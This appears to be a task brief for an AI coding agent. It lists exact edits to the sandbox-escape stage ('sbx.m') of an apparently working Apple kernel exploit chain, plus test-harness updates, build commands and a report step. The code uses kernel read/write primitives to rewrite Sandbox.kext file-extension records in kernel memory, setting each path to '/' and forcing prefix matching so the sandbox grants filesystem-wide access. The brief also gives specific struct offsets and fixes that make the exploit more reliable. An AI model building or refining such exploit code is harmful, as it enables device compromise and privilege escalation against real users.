# Builder brief — SBX fix round 2 (exact mechanical edits)

Apply the edits below to `/root/gecko/Gecko/kexploit/pe/sbx.m` in order. Each OLD
block appears exactly once in the file. After the code edits, update the host test
harness and run it. Do not edit anything else. Do not commit.

## 1. sbx.m — 7 edits

### 1.1 header comment (line 110)

OLD:
```
// ext = {type @0x36, flags @0x38, path @0x40, pathlen @0x48, next @0x78}.
```
NEW:
```
// ext = {type @0x36, flags @0x38, path @0x40, pathlen @0x48, next @0x00}.
```

### 1.2 sbrd: also require the last byte of the 32-byte read to be mapped

OLD:
```
static bool sbrd(uint64_t addr, uint8_t *buf) {
    if (!addr || !K(addr) || !ds_isvalid(addr)) return false;
    ds_kread(addr, buf, KRW_LEN);
    return true;
}
```
NEW:
```
static bool sbrd(uint64_t addr, uint8_t *buf) {
    if (!addr || !K(addr) || !ds_isvalid(addr)) return false;
    if (!ds_isvalid(addr + KRW_LEN - 1)) return false;
    ds_kread(addr, buf, KRW_LEN);
    return true;
}
```

### 1.3 ext_sane: mach/iokit layout, unknowns, pathlen bound

OLD:
```
static bool ext_sane(const uint8_t *f) {
    uint8_t type = f[OFF_EXT_TYPE - 0x30];
    uint64_t a = rd64(f, 0x10), b = rd64(f, 0x18);
    if (type > 6) return false;
    if (type != EXT_TYPE_FILE) return K(b);            // mach/iokit: b is the name pointer
    return K(a) && b > 0 && b < 0x1000;                // file: a = path, b = pathlen
}
```
NEW:
```
static bool ext_sane(const uint8_t *f) {
    uint8_t type = f[OFF_EXT_TYPE - 0x30];
    uint64_t a = rd64(f, 0x10), b = rd64(f, 0x18);
    if (type > 6) return false;
    if (type == EXT_TYPE_FILE) return K(a) && b > 0 && b <= 0x1000;  // file: a = path, b = pathlen
    if (type == 1 || type == 2) return a == 0 && K(b);                // mach/iokit: +0x40 = 0, +0x48 = name ptr
    return true;                                                      // generic/other: no documented pointer fields
}
```

### 1.4 score_ext_set: storage-bucket key check is a u8 < 9, not a string

OLD:
```
            if (b >= N_CLASS_BUCKETS ||
                key_is_name(S(rd64(nb, OFF_NODE_KEY)), NULL, 0)) {
                score += 2;
            }
```
NEW:
```
            if (b < N_CLASS_BUCKETS) {
                if (key_is_name(S(rd64(nb, OFF_NODE_KEY)), NULL, 0)) score += 2;
            } else if (nb[OFF_NODE_KEY] < N_CLASS_BUCKETS) {
                score += 2;                                // esc key is a u8 storage-class index (0..8)
            }
```

### 1.5 rewrite_file_ext: short-path guard, write window at ext+0x38, origflags

OLD:
```
static bool rewrite_file_ext(uint64_t ext, struct fileext *rec) {
    uint8_t f[KRW_LEN], pb[KRW_LEN];
    if (!read_ext(ext, f) || f[OFF_EXT_TYPE - 0x30] != EXT_TYPE_FILE) return false;
    uint64_t path = rd64(f, 0x10), pathlen = rd64(f, 0x18);
    if (!K(path) || !ds_isvalid(path) || pathlen == 0 || pathlen > 0x1000) return false;
    if (!sbrd(path, pb)) return false;

    pb[0] = '/';
    pb[1] = 0;
    ds_kwrite(path, pb, KRW_LEN);                       // 32-byte RMW, rest of the chunk unchanged
    // path first, then length: a concurrent eval sees at worst a non-matching pair.

    *(uint64_t *)(f + 0x18) = 1;                        // pathlen = 1
    *(uint32_t *)(f + 0x08) &= ~EXT_FLAG_EXACT;         // force prefix matching
    ds_kwrite(ext + 0x30, f, KRW_LEN);

    if (rec) {
        rec->ext = ext;
        rec->path = path;
        rec->origlen = pathlen;
        rec->origflags = rd32(f, 0x08) | EXT_FLAG_EXACT;
    }
    return true;
}
```
NEW:
```
static bool rewrite_file_ext(uint64_t ext, struct fileext *rec) {
    uint8_t f[KRW_LEN], pb[KRW_LEN], w[KRW_LEN];
    if (!read_ext(ext, f) || f[OFF_EXT_TYPE - 0x30] != EXT_TYPE_FILE) return false;
    uint64_t path = rd64(f, 0x10), pathlen = rd64(f, 0x18);
    if (!K(path) || !ds_isvalid(path) || pathlen == 0 || pathlen > 0x1000) return false;
    if (pathlen + 1 < KRW_LEN) return false;            // 32-byte write needs 32 usable bytes
    if (!sbrd(path, pb)) return false;

    pb[0] = '/';
    pb[1] = 0;
    ds_kwrite(path, pb, KRW_LEN);                       // 32-byte RMW, rest of the chunk unchanged
    // path first, then length: a concurrent eval sees at worst a non-matching pair.

    if (!sbrd(ext + 0x38, w)) return false;             // window +0x38..+0x57: flags, path, pathlen, has_id, storage_class, id
    *(uint64_t *)(w + 0x10) = 1;                        // pathlen (ext+0x48) = 1
    *(uint32_t *)(w + 0x00) &= ~EXT_FLAG_EXACT;         // flags (ext+0x38): force prefix matching
    ds_kwrite(ext + 0x38, w, KRW_LEN);

    if (rec) {
        rec->ext = ext;
        rec->path = path;
        rec->origlen = pathlen;
        rec->origflags = rd32(f, 0x08);
    }
    return true;
}
```

### 1.6 rewrite_table: walk the 9 class buckets only, follow next @0x00

OLD:
```
    for (int b = 0; b < N_BUCKETS; b++) {
        uint8_t hb[KRW_LEN];
        if (!sbrd(ext_set + b * 8, hb)) {
            sbx_log("bucket %d: unreadable", b);
            continue;
        }
```
NEW:
```
    for (int b = 0; b < N_CLASS_BUCKETS; b++) {
        uint8_t hb[KRW_LEN];
        if (!sbrd(ext_set + b * 8, hb)) {
            sbx_log("bucket %d: unreadable", b);
            continue;
        }
```

OLD:
```
                uint8_t xb[KRW_LEN], f[KRW_LEN];
                if (!sbrd(ext + 0x60, xb)) break;       // covers next @0x78
                uint64_t next = S(rd64(xb, 0x18));
```
NEW:
```
                uint8_t xb[KRW_LEN], f[KRW_LEN];
                if (!sbrd(ext, xb)) break;              // class-bucket chain: next @0x00
                uint64_t next = S(rd64(xb, 0x00));
```

### 1.7 rewrite_table: MAX_FILEEXTS is a log cap only, never a rewrite cap

OLD:
```
                    if (type == EXT_TYPE_FILE && *nrec < MAX_FILEEXTS) {
                        struct fileext *rec = &recs[(*nrec)++];
                        char pfx[20];
                        path_prefix(rd64(f, 0x10), pfx, sizeof(pfx));
                        if (log_node) {
                            sbx_log("  ext 0x%llx file flags=0x%x pathlen=%llu path=\"%.17s\"",
                                    ext, flags, (unsigned long long)rd64(f, 0x18), pfx);
                        }
                        if (rewrite_file_ext(ext, rec)) rewritten++;
                        else if (log_node) sbx_log("  ext 0x%llx: not rewritable", ext);
                    } else if (log_node) {
```
NEW:
```
                    if (type == EXT_TYPE_FILE) {
                        char pfx[20];
                        path_prefix(rd64(f, 0x10), pfx, sizeof(pfx));
                        if (log_node) {
                            sbx_log("  ext 0x%llx file flags=0x%x pathlen=%llu path=\"%.17s\"",
                                    ext, flags, (unsigned long long)rd64(f, 0x18), pfx);
                        }
                        struct fileext *rec = (*nrec < MAX_FILEEXTS) ? &recs[*nrec] : NULL;
                        if (rewrite_file_ext(ext, rec)) { rewritten++; if (rec) (*nrec)++; }
                        else if (log_node) sbx_log("  ext 0x%llx: not rewritable", ext);
                    } else if (log_node) {
```

## 2. Regenerate the harness include from sbx.m

Run:
```
python3 - <<'EOF'
src = open('/root/gecko/Gecko/kexploit/pe/sbx.m').read().splitlines(True)
a = next(i for i,l in enumerate(src) if 'Sandbox.kext 2401.40.25.0.0' in l) - 1
b = next(i for i,l in enumerate(src) if l.strip() == '// broken')
open('/tmp/sbxfix/hosttest/sbx_block.inc','w').write(''.join(src[a:b]))
EOF
```

## 3. /tmp/sbxfix/hosttest/sbx_host_test.c — 14 exact replacements

1) OLD: `put64(EXT_MACH + 0x78, EXT_IOK);`
   NEW: `put64(EXT_MACH + 0x00, EXT_IOK);`
2) OLD: `put64(EXT_IOK + 0x78, EXT_F1);`
   NEW: `put64(EXT_IOK + 0x00, EXT_F1);`
3) OLD: `put64(EXT_F1 + 0x78, EXT_F2);`
   NEW: `put64(EXT_F1 + 0x00, EXT_F2);`
4) OLD: `put64(EXT_F2 + 0x48, 45); put64(EXT_F2 + 0x78, 0);`
   NEW: `put64(EXT_F2 + 0x48, 45); put64(EXT_F2 + 0x00, 0);`
5) OLD: `put64(EXT_F3 + 0x48, 4); put64(EXT_F3 + 0x78, 0);`
   NEW: `put64(EXT_F3 + 0x48, 4); put64(EXT_F3 + 0x00, 0);`
6) OLD: `CHECK(rewritten == 3 && nrec == 3);`
   NEW: `CHECK(rewritten == 2 && nrec == 2);`   // PATH3 len 4 -> pathlen+1=5 < 32 -> skipped
7) OLD: `CHECK(memcmp(ptr(PATH3), "/\0mp", 5) == 0);         // only [0..1] changed`
   NEW: `CHECK(memcmp(ptr(PATH3), "/tmp\0", 5) == 0);       // short path: untouched`
8) OLD: `CHECK(get64(EXT_F3 + 0x48) == 1 && ptr(EXT_F3)[0x38] == 0x00);`
   NEW: `CHECK(get64(EXT_F3 + 0x48) == 4 && ptr(EXT_F3)[0x38] == 0x00);`
9) OLD: `CHECK(get64(EXT_F1 + 0x78) == EXT_F2 && get64(EXT_F2 + 0x78) == 0 && get64(EXT_MACH + 0x78) == EXT_IOK && get64(EXT_IOK + 0x78) == EXT_F1);`
   NEW: `CHECK(get64(EXT_F1 + 0x00) == EXT_F2 && get64(EXT_F2 + 0x00) == 0 && get64(EXT_MACH + 0x00) == EXT_IOK && get64(EXT_IOK + 0x00) == EXT_F1);`
10) OLD: `CHECK(recs[0].ext == EXT_IOK || recs[0].ext == EXT_F1 || recs[0].ext == EXT_F3);  // iokit ext is never a "file ext"`
    NEW: `CHECK(nrec == 2 && recs[0].ext == EXT_F1 && recs[1].ext == EXT_F2);`
11) OLD: `(a == EXT_F1 + 0x30) || (a == EXT_F2 + 0x30) || (a == EXT_F3 + 0x30);`
    NEW: `(a == EXT_F1 + 0x38) || (a == EXT_F2 + 0x38);`
12) OLD: `CHECK(nwr == 3 + 2 + 2 + 1);                        // 3 structs + 2 chunks (PATH1) + 2 chunks (PATH2) + 1 chunk (PATH3)`
    NEW: `CHECK(nwr == 4);                                     // 2 rewritten exts x 2 writes`
13) Before the `// 3. sbx_escape end to end` block (after `puts("--- write-set ok");`) insert:
```
    // restore the two long-path fixtures so sbx_escape rewrites them again
    memcpy(ptr(PATH1), before_p1, 0x60);
    memcpy(ptr(PATH2), before_p2, 0x60);
    put64(EXT_F1 + 0x48, 52);
    put64(EXT_F2 + 0x48, 45);
```
14) OLD: `CHECK(nwr == 8 && access("/tmp/sbxfix/hosttest/probe", F_OK) != 0);   // rewritten again, probe file unlinked`
    NEW: `CHECK(nwr == 4 && access("/tmp/sbxfix/hosttest/probe", F_OK) != 0);   // rewritten again, probe file unlinked`

## 4. Build + run the harness

```
cd /tmp/sbxfix/hosttest && cc -g -fsanitize=address,undefined -o sbx_host_test sbx_host_test.c && ./sbx_host_test; echo EXIT=$?
```

It must exit 0 and end with `--- all checks passed`.

## 5. Report

Write `/root/gecko/docs/sbx-fix-round2-builder.md` containing:
- "edits applied: 1.1 .. 1.7, harness 1..14"
- the `cc` + `./sbx_host_test` output tail (last 10 lines) and EXIT code
- any line that did not match exactly (and what you did).
